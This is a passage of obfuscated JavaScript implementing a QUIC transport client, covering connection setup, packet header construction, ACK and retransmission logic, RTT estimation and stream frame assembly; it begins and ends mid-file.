                    'rxBytes': 0x0,
                    'txBytes': 0x0,
                    'dropped': 0x0,
                    'retransmits': 0x0
                };
                continue;
            case '33':
                this['registrationFailed'] = ![];
                continue;
            case '34':
                this['pingPending'] = ![];
                continue;
            case '35':
                this[kI(0x1e4)] = a['onStream'] || function () {
                };
                continue;
            case '36':
                this[kI(0xc9f)] = a['serverName'] || a[kI(0x995)];
                continue;
            case '37':
                this[kI(0x340)] = a['logger'];
                continue;
            case '38':
                this[kI(0x10eb)] = b[kI(0xa58)](0x2, this[kI(0x625)]);
                continue;
            case '39':
                this[kI(0x44e)] = [];
                continue;
            case '40':
                this['localParameters'] = a0ct([
                    [
                        a0c7[kI(0x5d9)],
                        this[kI(0x314)]
                    ],
                    [
                        a0c7[kI(0xf66)],
                        this['localMaxData']
                    ],
                    [
                        a0c7[kI(0x466)],
                        this[kI(0x1024)]
                    ],
                    [
                        a0c7[kI(0x11a5)],
                        this[kI(0x1024)]
                    ],
                    [
                        a0c7[kI(0x955)],
                        this[kI(0x1024)]
                    ],
                    [
                        a0c7[kI(0xf9a)],
                        b[kI(0xa2)](0x1, 0x18)
                    ],
                    [
                        a0c7['initialMaxStreamsUni'],
                        b[kI(0x391)](0x1, 0x18)
                    ],
                    [
                        a0c7[kI(0x2f9)],
                        this[kI(0x625)]
                    ],
                    [
                        a0c7[kI(0x1a9)],
                        0x8
                    ],
                    [
                        a0c7[kI(0x7c5)],
                        this[kI(0x31a)]
                    ]
                ]);
                continue;
            case '41':
                this[kI(0xba1)] = null;
                continue;
            case '42':
                this[kI(0x523)] = 0x0;
                continue;
            case '43':
                this[kI(0xcec)] = a[kI(0xcec)];
                continue;
            case '44':
                this['pnSend'] = [
                    0x0,
                    0x0,
                    0x0
                ];
                continue;
            case '45':
                this[kI(0xf19)] = ![];
                continue;
            case '46':
                this[kI(0xc13)] = a[kI(0xc13)] || function () {
                };
                continue;
            case '47':
                this[kI(0x106c)] = null;
                continue;
            case '48':
                this[kI(0xd6d)] = null;
                continue;
            case '49':
                this[kI(0x582)] = 0x0;
                continue;
            case '50':
                this[kI(0xff4)] = [];
                continue;
            case '51':
                this[kI(0x86a)] = [];
                continue;
            case '52':
                this[kI(0xc20)] = ![];
                continue;
            case '53':
                this['lastEliciting'] = 0x0;
                continue;
            case '54':
                this[kI(0x84a)] = [
                    new a0cl(this),
                    new a0cl(this),
                    new a0cl(this)
                ];
                continue;
            case '55':
                this[kI(0x10ee)] = null;
                continue;
            case '56':
                this[kI(0xc16)] = a[kI(0xc16)] || function () {
                };
                continue;
            case '57':
                this[kI(0xf29)] = [
                    new a0cm(),
                    new a0cm(),
                    new a0cm()
                ];
                continue;
            case '58':
                this[kI(0x6f2)] = new Map();
                continue;
            case '59':
                this[kI(0xc3a)] = [
                    ![],
                    ![],
                    ![]
                ];
                continue;
            case '60':
                this[kI(0xfe1)] = null;
                continue;
            case '61':
                this['idleTimeout'] = b[kI(0x6c2)](a[kI(0x314)], undefined) ? 0x7530 : a[kI(0x314)];
                continue;
            case '62':
                this[kI(0x1061)] = [
                    -0x1,
                    -0x1,
                    -0x1
                ];
                continue;
            case '63':
                this[kI(0x3c1)] = b['ZDjws'](a[kI(0x3c1)], !![]);
                continue;
            case '64':
                this[kI(0x8b5)] = ![];
                continue;
            case '65':
                this['ourCid'] = a0k[kI(0x28f)](0x8);
                continue;
            case '66':
                this[kI(0xd56)] = [
                    [],
                    [],
                    []
                ];
                continue;
            case '67':
                this[kI(0x995)] = a[kI(0x995)];
                continue;
            case '68':
                this[kI(0xf43)] = 0x19;
                continue;
            case '69':
                this[kI(0x1d7)] = a[kI(0x1d7)] || b[kI(0xa58)](0xa, this[kI(0x625)]);
                continue;
            case '70':
                this['inFlight'] = [
                    [],
                    [],
                    []
                ];
                continue;
            case '71':
                this[kI(0x1161)] = ![];
                continue;
            case '72':
                this[kI(0x36c)] = a0k[kI(0x28f)](0x8);
                continue;
            case '73':
                this[kI(0x625)] = a['maxPacket'] || a0c0;
                continue;
            case '74':
                this[kI(0x3e2)] = [];
                continue;
            case '75':
                this['interval'] = null;
                continue;
            case '76':
                this[kI(0x63f)] = Buffer[kI(0xd72)](0x0);
                continue;
            }
            break;
        }
    }
    get [a0dc(0x68a)]() {
        const kJ = a0dc, a = {
                'lIUWu': function (b, c) {
                    return b === c;
                }
            };
        return a[kJ(0xce7)](this[kJ(0x11a)], !![]);
    }
    set [a0dc(0x68a)](a) {
        const kK = a0dc, b = { 'vfhvj': kK(0x1188) };
        this['_stoppedFlag'] = a === !![], this[kK(0x11a)] && !this['closed'] && !this[kK(0x3e3)] && this['close'](b[kK(0x95d)]);
    }
    [a0dc(0x342)]() {
        const kL = a0dc, a = {
                'zwMup': kL(0x8c2),
                'QmgsY': function (b, c) {
                    return b + c;
                },
                'TtvEi': kL(0x58c),
                'vLmNC': kL(0x163),
                'TRPAT': kL(0x384),
                'VJITZ': kL(0xc30)
            };
        return new Promise((b, c) => {
            const kN = kL, d = {
                    'VMjei': function (f, g) {
                        const kM = a0b;
                        return a[kM(0xd4d)](f, g);
                    },
                    'agSac': a[kN(0x6e6)]
                };
            this['settle'] = {
                'resolve': b,
                'reject': c
            }, this['socket'] = a0aJ[kN(0xf1d)](kN(0x291)), this[kN(0x10ee)]['on'](a[kN(0xe6)], f => {
                const kO = kN;
                try {
                    this[kO(0x92b)](f);
                } catch (g) {
                    this[kO(0xdfe)](a[kO(0xaa)] + g);
                }
            }), this[kN(0x10ee)]['on'](a[kN(0x677)], f => {
                const kP = kN;
                !this[kP(0xba1)] && this[kP(0xdfe)](d[kP(0x10e3)](d[kP(0x8f0)], f[kP(0x163)]));
            }), this[kN(0x10ee)][kN(0xfd1)](0x0, a['VJITZ'], () => this['_start']());
        });
    }
    [a0dc(0x2d2)]() {
        const kQ = a0dc, a = {
                'JetDi': kQ(0xeb9),
                'Phbku': function (d, f) {
                    return d + f;
                },
                'laiwj': function (d, f) {
                    return d + f;
                },
                'JYmTH': function (d, f) {
                    return d + f;
                },
                'DHcAs': kQ(0xa29),
                'ORglx': kQ(0xc41),
                'wcaxV': function (d, f, g) {
                    return d(f, g);
                }
            }, b = a[kQ(0xa13)]['split']('|');
        let c = 0x0;
        while (!![]) {
            switch (b[c++]) {
            case '0':
                this['lastReceived'] = Date[kQ(0x50d)]();
                continue;
            case '1':
                this[kQ(0x84a)][a0c2][kQ(0xbf1)](this[kQ(0xe05)][kQ(0x9bb)](), ![]);
                continue;
            case '2':
                this[kQ(0x340)][kQ(0x16d)](a['Phbku'](a['laiwj'](a[kQ(0x3b2)](a['JYmTH']('quic\x20dial\x20', this[kQ(0x995)]), ':') + this[kQ(0xcec)] + kQ(0x6cc) + this['alpn'], a['DHcAs']), this[kQ(0x36c)][kQ(0x1165)](a[kQ(0x421)])));
                continue;
            case '3':
                this[kQ(0xb6a)] = Date[kQ(0x50d)]();
                continue;
            case '4':
                this['keys'][a0c2] = a[kQ(0x10f4)](a0ci, this['peerCid'], !![]);
                continue;
            case '5':
                this['_tick']();
                continue;
            case '6':
                this['interval'] = a[kQ(0x10f4)](setInterval, () => this[kQ(0x99e)](), 0x14);
                continue;
            }
            break;
        }
    }
    ['_tick']() {
        const kR = a0dc, a = {
                'PEidA': function (d, f) {
                    return d >= f;
                },
                'siHEX': function (d, f) {
                    return d < f;
                },
                'MMhuD': function (d, f) {
                    return d < f;
                },
                'ObCmW': function (d, f) {
                    return d === f;
                },
                'jIwZJ': function (d, f) {
                    return d - f;
                },
                'ObeQR': function (d, f) {
                    return d + f;
                },
                'bDHIF': kR(0xcd7),
                'mXwvY': function (d, f) {
                    return d - f;
                }
            };
        if (this[kR(0xba1)])
            return;
        const b = Date[kR(0x50d)]();
        this[kR(0x98d)](b);
        this[kR(0x87)] && this['handshakeComplete'] && a[kR(0x621)](b - this[kR(0xb6a)], this['keepAlive']) && (this[kR(0xfdd)] = !![]);
        let c = 0x0;
        while (c < 0x10 && a[kR(0xa34)](this[kR(0xa5)](), this[kR(0x119e)]) && (a['MMhuD'](this[kR(0xaa1)](), this[kR(0x85)]()) || this['_ackDue']() || this[kR(0x3e3)])) {
            const d = this[kR(0x528)]();
            if (a[kR(0xf2)](d, null))
                break;
            this['_transmit'](d), c += 0x1;
        }
        a['jIwZJ'](b, this['lastReceived']) > Math[kR(0xab7)](this[kR(0x314)], 0x3a98) && this[kR(0xdfe)](a[kR(0xe41)](a[kR(0x7d0)] + a['mXwvY'](b, this[kR(0x3ac)]), 'ms'));
    }
    [a0dc(0xa5)]() {
        const kS = a0dc, a = {
                'uhfvq': function (b, c) {
                    return b + c;
                }
            };
        return a['uhfvq'](this[kS(0xadb)][0x0][kS(0x77b)] + this[kS(0xadb)][0x1][kS(0x77b)], this[kS(0xadb)][0x2][kS(0x77b)]);
    }
    [a0dc(0x4d8)]() {
        const kT = a0dc, a = {
                'sqAAX': function (b, c) {
                    return b < c;
                },
                'QuXUY': function (b, c) {
                    return b !== c;
                }
            };
        for (let b = 0x0; a[kT(0x4d4)](b, 0x3); b++) {
            if (a['QuXUY'](this['keys'][b], null) && this[kT(0xc3a)][b] && this[kT(0xd56)][b]['length'])
                return !![];
        }
        return ![];
    }
    ['_inFlightBytes']() {
        const kU = a0dc, a = {
                'jBsTk': function (c, d) {
                    return c < d;
                }
            };
        let b = 0x0;
        for (let c = 0x0; a[kU(0x188)](c, 0x3); c++) {
            for (const d of this[kU(0xadb)][c]) {
                b += d[kU(0x18f)];
            }
        }
        return b;
    }
    [a0dc(0x85)]() {
        const kV = a0dc;
        return this['handshakeComplete'] ? this[kV(0xa0c)] : Infinity;
    }
    [a0dc(0x10a3)]() {
        const kW = a0dc, a = {
                'BNveq': function (b, c) {
                    return b * c;
                }
            };
        return Math[kW(0xab7)](a[kW(0x1f3)](this[kW(0xa5c)], Math[kW(0x74e)](0x2, this[kW(0x943)])), 0x14);
    }
    ['_recordRttSample'](a) {
        const kX = a0dc, b = {
                'EOHxV': function (c, d) {
                    return c === d;
                },
                'EWFQW': function (c, d) {
                    return c / d;
                },
                'BROnf': function (c, d) {
                    return c + d;
                },
                'DJKSK': function (c, d) {
                    return c * d;
                },
                'nBZIG': function (c, d) {
                    return c - d;
                },
                'CneTI': function (c, d) {
                    return c + d;
                },
                'vnqLY': function (c, d) {
                    return c + d;
                },
                'RBUzb': function (c, d) {
                    return c * d;
                }
            };
        b[kX(0x455)](this['srtt'], null) ? (this[kX(0x235)] = a, this[kX(0x190)] = b[kX(0xe0f)](a, 0x2)) : (this['rttvar'] = b[kX(0xe0f)](b[kX(0x806)](b[kX(0x50c)](this['rttvar'], 0x3), Math[kX(0xf2b)](b[kX(0x1105)](this[kX(0x235)], a))), 0x4), this[kX(0x235)] = b[kX(0xe0f)](b[kX(0x33c)](b[kX(0x50c)](this[kX(0x235)], 0x7), a), 0x8)), this[kX(0xa5c)] = Math[kX(0x1013)](b[kX(0x5b1)](b['CneTI'](this[kX(0x235)], b['RBUzb'](0x4, this[kX(0x190)])), this[kX(0xf43)]));
    }
    [a0dc(0xac5)](a) {
        const kY = a0dc, b = {
                'ZPqnc': function (c, d) {
                    return c / d;
                },
                'dCeip': function (c, d) {
                    return c * d;
                },
                'zsrmi': function (c, d) {
                    return c + d;
                },
                'egMUP': function (c, d) {
                    return c + d;
                },
                'AzFNV': kY(0xbb6),
                'ytPDe': kY(0x574),
                'GWYRp': function (c, d) {
                    return c === d;
                }
            };
        this[kY(0xa7e)] = Math[kY(0xab7)](Math['floor'](b[kY(0x3be)](this[kY(0xa0c)], 0x2)), b[kY(0xef2)](0x2, this[kY(0x10eb)])), this[kY(0xa0c)] = this[kY(0x10eb)], this[kY(0x340)]['debug'](b['zsrmi'](b[kY(0x8d0)](b['egMUP'](b[kY(0x8d0)](b[kY(0x1027)](kY(0x51a) + a0c5[a], b[kY(0xa9c)]), this[kY(0xa0c)]) + b['ytPDe'], this[kY(0xa7e)]), '\x20srtt=') + (b[kY(0x2f0)](this[kY(0x235)], null) ? '-' : Math[kY(0x1013)](this['srtt'])), 'ms'));
    }
    [a0dc(0x98d)](a) {
        const kZ = a0dc, b = {
                'dypdw': function (c, d) {
                    return c < d;
                },
                'jBHqp': function (c, d) {
                    return c - d;
                },
                'RmYSg': function (c, d) {
                    return c + d;
                },
                'eqNWF': function (c, d) {
                    return c + d;
                },
                'wjgyE': function (c, d) {
                    return c + d;
                },
                'DJiyf': kZ(0x54e),
                'RAWMe': kZ(0xcaf),
                'tuEsR': function (c, d) {
                    return c > d;
                },
                'VrypY': function (c, d) {
                    return c + d;
                },
                'PUAEL': kZ(0xab8),
                'mRBTD': kZ(0xa35)
            };
        for (let c = 0x0; c < 0x3; c++) {
            const d = this[kZ(0xadb)][c];
            if (!d[kZ(0x77b)])
                continue;
            if (b['dypdw'](b[kZ(0x88c)](a, d[0x0]['time']), this[kZ(0x10a3)]()))
                continue;
            const f = d[0x0];
            this[kZ(0xadb)][c] = d[kZ(0xb3a)](0x1), this[kZ(0x506)](c, f), this['retransmits'] += 0x1, this[kZ(0x964)][kZ(0x582)] += 0x1, this[kZ(0x943)] += 0x1, this[kZ(0x340)][kZ(0x16d)](b[kZ(0x944)](b[kZ(0xf89)](b[kZ(0xf89)](b[kZ(0xc58)](b[kZ(0xc58)](b[kZ(0xc58)](b[kZ(0x9fc)], a0c5[c]), kZ(0x1103)), f['pn']) + b[kZ(0xd09)], this['inFlight'][c][kZ(0x77b)]), kZ(0xe88)), this['_ptoDuration']()));
            if (b['tuEsR'](this[kZ(0x582)], 0x18)) {
                this[kZ(0xdfe)](b[kZ(0xf89)](b['VrypY'](b['PUAEL'], this[kZ(0x582)]), b[kZ(0xd33)]));
                return;
            }
        }
    }
    ['_returnLost'](a, b) {
        const l0 = a0dc, c = {
                'quUVw': function (d, f) {
                    return d + f;
                }
            };
        b['crypto'] && this[l0(0x84a)][a][l0(0x6f9)]([b[l0(0xf52)]]);
        for (const d of b[l0(0x6f2)]) {
            d[l0(0x536)][l0(0x6a5)]['lossRanges']([{
                    'start': d[l0(0xed8)],
                    'length': d['length']
                }]), d[l0(0x257)] && d['stream'][l0(0x6a5)]['lossRanges']([{
                    'start': c[l0(0x290)](d[l0(0xed8)], d['length']),
                    'length': 0x0,
                    'fin': !![]
                }]), this[l0(0x8d8)](d[l0(0x536)]);
        }
    }
    ['onSendProgress']() {
        const l1 = a0dc;
        this[l1(0x582)] = 0x0, this[l1(0x943)] = 0x0;
    }
    [a0dc(0xc07)](a, b) {
        const l2 = a0dc, c = {
                'sMNPa': function (d, f) {
                    return d === f;
                },
                'MVovJ': function (d, f) {
                    return d + f;
                },
                'UgZGw': function (d, f) {
                    return d + f;
                },
                'jhyQN': function (d, f) {
                    return d + f;
                },
                'YLQqr': l2(0xa0),
                'ymHBX': l2(0x53d)
            };
        if (c[l2(0x585)](this['keys'][a], null))
            return;
        this[l2(0xbfb)][a] = null, this[l2(0xadb)][a] = [], this['log'][l2(0x16d)](c[l2(0xed9)](c['UgZGw'](c[l2(0x73a)](c[l2(0x302)] + a0c5[a], c['ymHBX']), b), ')'));
    }
    [a0dc(0xd62)]() {
        const l3 = a0dc, a = {
                'FBJUA': function (k, l) {
                    return k === l;
                },
                'uXCjm': function (k, l) {
                    return k(l);
                },
                'nNRDK': function (k, l) {
                    return k + l;
                },
                'miXoX': function (k, l) {
                    return k === l;
                }
            }, b = a0c3, c = this[l3(0xbfb)][b];
        if (a[l3(0x513)](c, null) || !this[l3(0xc3a)][b] || this[l3(0xd56)][b]['length'] === 0x0)
            return;
        const d = a[l3(0x1116)](a0cq, this[l3(0xd56)][b]['slice'](-0x10));
        this[l3(0xc3a)][b] = ![];
        const f = this[l3(0x1fa)][b]++, g = this['_header'](b, a[l3(0xf93)](a0bZ + d['length'], 0x10), f), h = Buffer[l3(0x10da)]([
                g['header'],
                g[l3(0x5e4)]
            ]), i = Buffer[l3(0x10da)]([
                h,
                c[l3(0x6a5)][l3(0x469)](f, h, d)
            ]), j = a0cn(c[l3(0x6a5)], i, g[l3(0xb79)], g[l3(0x942)]);
        if (a[l3(0x34a)](j, null)) {
            this['ackPending'][b] = !![];
            return;
        }
        this['_transmit']({
            'epoch': b,
            'packet': j,
            'pn': f,
            'meta': {
                'crypto': null,
                'streams': []
            },
            'ackEliciting': ![]
        });
    }
    [a0dc(0x6b6)]() {
        const l4 = a0dc, a = {
                'FJEch': l4(0x634),
                'kxrKy': 'handshake\x20confirmed'
            }, b = a['FJEch'][l4(0x136)]('|');
        let c = 0x0;
        while (!![]) {
            switch (b[c++]) {
            case '0':
                this[l4(0xc07)](a0c2, a['kxrKy']);
                continue;
            case '1':
                this['confirmed'] = !![];
                continue;
            case '2':
                if (this[l4(0x1161)] || !this[l4(0x8b5)] || !this[l4(0xc20)])
                    return;
                continue;
            case '3':
                this[l4(0xc07)](a0c3, a[l4(0x67d)]);
                continue;
            case '4':
                this[l4(0xd62)]();
                continue;
            }
            break;
        }
    }
    [a0dc(0xf1b)](a) {
        const l5 = a0dc, b = {
                'QodiB': function (d, f) {
                    return d === f;
                },
                'GwZjZ': function (d, f) {
                    return d + f;
                },
                'bEpAB': function (d, f) {
                    return d + f;
                },
                'qKrKO': function (d, f) {
                    return d === f;
                },
                'MPzef': function (d, f) {
                    return d + f;
                },
                'yQByJ': function (d, f) {
                    return d + f;
                },
                'fhsXi': function (d, f) {
                    return d + f;
                },
                'WAmWx': function (d, f) {
                    return d + f;
                }
            }, c = 0x10;
        if (b[l5(0xa46)](a, a0c4))
            return b['GwZjZ'](b[l5(0xa77)](0x1, this['peerCid'][l5(0x77b)]), a0bZ) + c;
        if (b[l5(0x637)](a, a0c3))
            return b[l5(0xa77)](b['MPzef'](b['MPzef'](b[l5(0xea2)](b[l5(0x6fd)](b[l5(0xfcc)](b[l5(0xfcc)](b[l5(0x72c)](0x1, 0x4), 0x1), this[l5(0x36c)][l5(0x77b)]), 0x1), this[l5(0x31a)][l5(0x77b)]), 0x2), a0bZ), c);
        return b[l5(0xea2)](b[l5(0xea2)](b[l5(0x6d6)](b[l5(0x72c)](b[l5(0xea2)](b[l5(0xea2)](b[l5(0xea2)](b['GwZjZ'](0x1, 0x4), 0x1), this['peerCid'][l5(0x77b)]), 0x1), this['ourCid'][l5(0x77b)]) + a0c8(this[l5(0xffb)][l5(0x77b)]), this['peerToken'][l5(0x77b)]) + 0x2, a0bZ), c);
    }
    ['_header'](a, b, c) {
        const l6 = a0dc, d = {
                'ecyZY': function (k, l) {
                    return k >>> l;
                },
                'OdKCB': function (k, l) {
                    return k === l;
                },
                'IDbFQ': function (k, l) {
                    return k | l;
                },
                'zvwox': function (k, l) {
                    return k << l;
                },
                'kAViI': function (k, l) {
                    return k - l;
                },
                'dRMoB': function (k, l) {
                    return k + l;
                },
                'ixaAL': function (k, l) {
                    return k | l;
                },
                'dkLia': function (k, l) {
                    return k << l;
                }
            }, f = new a0cb(), g = Buffer[l6(0xd72)](a0bZ);
        g['writeUInt32BE'](d[l6(0xbab)](c, 0x0), 0x0);
        if (d[l6(0x341)](a, a0c4))
            return f[l6(0xc1b)](d[l6(0xde6)](0x40, d['zvwox'](this[l6(0xc34)], 0x2)) | d[l6(0xac7)](a0bZ, 0x1)), f[l6(0x18f)](this['peerCid']), {
                'header': f[l6(0xb87)](),
                'pnBytes': g,
                'pnOffset': d[l6(0x890)](0x1, this[l6(0x36c)]['length']),
                'long': ![]
            };
        const h = a === a0c2 ? 0x0 : 0x2;
        f[l6(0xc1b)](d[l6(0x6de)](0xc0 | d[l6(0x223)](h, 0x4), d[l6(0xac7)](a0bZ, 0x1))), f[l6(0xe31)](a0bT), f[l6(0xc1b)](this[l6(0x36c)]['length'])[l6(0x18f)](this[l6(0x36c)]);
        d[l6(0x341)](a, a0c2) ? (f[l6(0xc1b)](this[l6(0x31a)][l6(0x77b)])['bytes'](this[l6(0x31a)]), f[l6(0x9af)](this[l6(0xffb)]['length']), this[l6(0xffb)][l6(0x77b)] && f[l6(0x18f)](this['peerToken'])) : f[l6(0xc1b)](0x0)[l6(0x18f)](Buffer[l6(0xd72)](0x0));
        const i = Buffer[l6(0xd72)](0x2);
        i['writeUInt16BE'](d[l6(0x6de)](0x4000, b), 0x0), f[l6(0x18f)](i);
        const j = f[l6(0xb87)]();
        return {
            'header': j,
            'pnBytes': g,
            'pnOffset': j['length'],
            'long': !![]
        };
    }
    [a0dc(0x30c)]() {
        const l7 = a0dc, a = {
                'uBjyp': function (b, c) {
                    return b === c;
                }
            };
        for (const b of [
                a0c2,
                a0c3,
                a0c4
            ]) {
            if (a[l7(0xabd)](this['keys'][b], null))
                continue;
            if (this['ackPending'][b] && this[l7(0xd56)][b][l7(0x77b)])
                return b;
            if (this[l7(0x954)](b)[l7(0x77b)])
                return b;
            if (this[l7(0x84a)][b][l7(0x1f5)][l7(0x77b)])
                return b;
            if (a[l7(0xabd)](b, a0c4) && (this[l7(0x44e)]['length'] || this['creditReady']['length'] || this['pingPending'] || this[l7(0x3e3)]))
                return b;
        }
        return -0x1;
    }
    [a0dc(0x954)](a) {
        const l8 = a0dc;
        return this[l8(0xff4)][l8(0x111e)](b => b['epoch'] === a);
    }
    [a0dc(0x528)]() {
        const l9 = a0dc, a = {
                'vNaAx': function (o, p) {
                    return o < p;
                },
                'pWJxV': function (o, p) {
                    return o - p;
                },
                'fEveS': function (o, p) {
                    return o(p);
                },
                'feQfW': function (o, p) {
                    return o - p;
                },
                'PmWAs': function (o, p) {
                    return o - p;
                },
                'KdKCl': function (o, p) {
                    return o === p;
                },
                'hrFBy': function (o, p) {
                    return o - p;
                },
                'xAMtz': 'close',
                'KFcok': l9(0xe27),
                'FrUQL': function (o, p) {
                    return o === p;
                },
                'IOpnG': function (o, p) {
                    return o - p;
                },
                'XTHvV': function (o, p) {
                    return o - p;
                },
                'iuLXd': function (o, p) {
                    return o > p;
                },
                'atFQt': function (o, p) {
                    return o + p;
                },
                'oVadW': function (o, p) {
                    return o + p;
                },
                'WSmrK': 'packet\x20too\x20small\x20for\x20header\x20protection\x20sample',
                'sFbBi': function (o, p) {
                    return o(p);
                }
            }, b = this['_pickEpoch']();
        if (a[l9(0x1a8)](b, 0x0))
            return null;
        let c = a[l9(0xc88)](this[l9(0x625)], this[l9(0xf1b)](b));
        if (c < 0x10)
            return null;
        const d = [], f = {
                'crypto': null,
                'streams': [],
                'ping': ![],
                'closing': ![],
                'oneOff': ![]
            };
        if (this[l9(0xc3a)][b] && this[l9(0xd56)][b]['length']) {
            const o = a[l9(0x1186)](a0cq, this[l9(0xd56)][b][l9(0xb3a)](-0x10));
            d[l9(0x685)](o), c -= o[l9(0x77b)], this['ackPending'][b] = ![];
        }
        for (const p of this[l9(0x954)](b)) {
            if (p[l9(0x561)][l9(0x77b)] > a['feQfW'](c, 0x10))
                break;
            d[l9(0x685)](p[l9(0x561)]), c -= p[l9(0x561)][l9(0x77b)], this[l9(0xff4)][l9(0xedd)](this[l9(0xff4)][l9(0xa15)](p), 0x1), f[l9(0xe54)] = !![];
        }
        const g = this[l9(0x84a)][b];
        if (g['pending']['length'] && c > 0x10) {
            const q = g[l9(0xa04)](a['PmWAs'](c, 0xc)), r = new a0cb();
            r['byte'](a0c6['crypto'])['varint'](q[l9(0xed8)])[l9(0x9af)](q['length'])['bytes'](q[l9(0x18f)]);
            const s = r['build']();
            d[l9(0x685)](s), c -= s['length'], f[l9(0xf52)] = q;
        }
        a['KdKCl'](b, a0c4) && (this['_creditFrames'](d, f, c), this[l9(0x642)](d, f, Math[l9(0x640)](c, a[l9(0x8bb)](this[l9(0x85)](), this[l9(0xaa1)]()))));
        if (b === a0c4 && this[l9(0x3e3)]) {
            const t = new a0cb();
            t[l9(0xc1b)](a0c6[l9(0x579)])['varint'](0x0)[l9(0x9af)](0x0)[l9(0x18f)](Buffer[l9(0x877)](this[l9(0xfe1)] || a[l9(0x36a)], a['KFcok'])[l9(0x1b8)](0x0, 0x40)), d[l9(0x685)](t['build']()), f[l9(0x3e3)] = !![];
        } else
            a[l9(0x723)](b, a0c4) && this[l9(0xfdd)] && (d[l9(0x685)](Buffer[l9(0x877)]([a0c6['ping']])), this[l9(0xfdd)] = ![], f[l9(0xd8f)] = !![]);
        if (!d['length'])
            return null;
        let h = Buffer[l9(0x10da)](d);
        if (a[l9(0x723)](b, a0c2) && !this[l9(0x8b5)]) {
            const u = a[l9(0x1f2)](a['XTHvV'](a0c1, this[l9(0xf1b)](b)), h[l9(0x77b)]);
            a[l9(0xad9)](u, 0x0) && (h = Buffer[l9(0x10da)]([
                h,
                Buffer[l9(0xd72)](u)
            ]));
        }
        const i = this[l9(0x1fa)][b]++, j = b === a0c4 ? this[l9(0xf0a)][this[l9(0xc34)]] : this[l9(0xbfb)][b][l9(0x6a5)], k = this[l9(0x10d4)](b, a[l9(0xe58)](a[l9(0x1062)](a0bZ, h['length']), 0x10), i), l = Buffer[l9(0x10da)]([
                k['header'],
                k['pnBytes']
            ]), m = Buffer[l9(0x10da)]([
                l,
                j[l9(0x469)](i, l, h)
            ]), n = a0cn(j, m, k[l9(0xb79)], k[l9(0x942)]);
        if (n === null)
            return this['_fail'](a[l9(0xc08)]), null;
        return {
            'epoch': b,
            'packet': n,
            'pn': i,
            'meta': f,
            'ackEliciting': a[l9(0xfdf)](Boolean, f[l9(0xf52)] || f[l9(0x6f2)]['length'] || f[l9(0xd8f)] || f[l9(0x3e3)] || f[l9(0xe54)]),
            'summary': this[l9(0xb2c)](d)
        };
    }
    [a0dc(0xb2c)](a) {
        const la = a0dc, b = {
                'rEAzY': la(0x814),
                'csHer': function (d, f) {
                    return d === f;
                },
                'kuazs': function (d, f) {
                    return d === f;
                },
                'fZBpo': la(0xd8f),
                'xBwkX': la(0xd51),
                'qtEMz': function (d, f) {
                    return d === f;
                },
                'AtyhO': 'max-stream-data',
                'kSzbF': function (d, f) {
                    return d + f;
                }
            }, c = [];
        for (const d of a) {
            const f = d[0x0];
            if (f === a0c6[la(0x814)])
                c[la(0x685)](b[la(0xcc0)]);
            else {
                if (b[la(0x3fb)](f, a0c6['crypto']))
                    c[la(0x685)](la(0xf52));
                else {
                    if (b[la(0xab0)](f, a0c6[la(0xd8f)]))
                        c['push'](b[la(0x278)]);
                    else {
                        if (f === a0c6[la(0x536)])
                            c[la(0x685)](la(0x536));
                        else {
                            if (b[la(0xab0)](f, a0c6[la(0x8a2)]))
                                c['push'](b[la(0xa8e)]);
                            else {
                                if (b['qtEMz'](f, a0c6[la(0xaa0)]))
                                    c[la(0x685)](b[la(0x37d)]);
                                else
                                    f === a0c6[la(0x22a)] ? c[la(0x685)](la(0x44f)) : c['push'](b['kSzbF']('0x', f[la(0x1165)](0x10)));
                            }
                        }
                    }
                }
            }
        }
        return c['join'](',');
    }
    [a0dc(0xd70)](a, b, c) {
        const lb = a0dc, d = {
                'WdzgD': function (f, g) {
                    return f > g;
                },
                'NrXRY': function (f, g) {
                    return f - g;
                }
            };
        if (this[lb(0xc48)] && d[lb(0x10de)](c, 0xc)) {
            const f = new a0cb();
            f[lb(0xc1b)](a0c6[lb(0x8a2)])['varint'](this[lb(0xc49)]), a[lb(0x685)](f[lb(0xb87)]()), this['creditMaxData'] = ![], c -= a[d[lb(0xbb7)](a['length'], 0x1)][lb(0x77b)];
        }
        for (const g of this[lb(0x86a)]['slice']()) {
            if (c < 0x14)
                break;
            const h = new a0cb();
            h[lb(0xc1b)](a0c6[lb(0xaa0)])[lb(0x9af)](g['id'])[lb(0x9af)](g[lb(0x1063)]);
            const i = h[lb(0xb87)]();
            a[lb(0x685)](i), c -= i[lb(0x77b)];
            const j = this[lb(0x86a)][lb(0xa15)](g);
            this[lb(0x86a)][lb(0xedd)](j, 0x1);
        }
    }
    [a0dc(0x210)](a) {
        const lc = a0dc, b = {
                'sHzYH': function (c, d) {
                    return c === d;
                },
                'gbOPr': lc(0x69e)
            };
        if (a[lc(0x1134)])
            return a[lc(0x1134)];
        return b[lc(0x18a)](a[lc(0xcfc)], b[lc(0x1076)]) ? this[lc(0xd7)] : this[lc(0x523)];
    }
    ['_streamFrames'](a, b, c) {
        const ld = a0dc, d = {
                'BQYYt': function (f, g) {
                    return f - g;
                },
                'ZbTXn': function (f, g) {
                    return f - g;
                },
                'BuKHm': function (f, g) {
                    return f <= g;
                },
                'tPDAs': function (f, g) {
                    return f - g;
                },
                'niQci': function (f, g) {
                    return f | g;
                },
                'riHRc': function (f, g) {
                    return f | g;
                },
                'FuMUD': function (f, g) {
                    return f + g;
                },
                'cloRg': function (f, g) {
                    return f + g;
                }
            };
        for (const f of this[ld(0x44e)][ld(0xb3a)]()) {
            if (c < 0x18)
                break;
            const g = Math['min'](d[ld(0xeb2)](this[ld(0xbf2)], this[ld(0x4b9)]), d[ld(0xd23)](this[ld(0x210)](f), f[ld(0x336)]));
            if (d[ld(0x861)](g, 0x0))
                break;
            const h = f[ld(0x6a5)][ld(0xa04)](Math[ld(0x640)](d[ld(0xfa2)](c, 0x14), g));
            if (h === null) {
                if (f['send'][ld(0xf4d)]()) {
                    const n = new a0cb();
                    n[ld(0xc1b)](d[ld(0x78c)](d[ld(0x26e)](a0c6[ld(0x536)], 0x4) | 0x2, 0x1))[ld(0x9af)](f['id'])[ld(0x9af)](f[ld(0x6a5)][ld(0xb72)][ld(0x77b)])['varint'](0x0);
                    const o = n[ld(0xb87)]();
                    a[ld(0x685)](o), c -= o[ld(0x77b)], b[ld(0x6f2)][ld(0x685)]({
                        'stream': f,
                        'start': f[ld(0x6a5)]['data'][ld(0x77b)],
                        'length': 0x0,
                        'fin': !![]
                    });
                } else
                    this[ld(0xe99)](f);
                continue;
            }
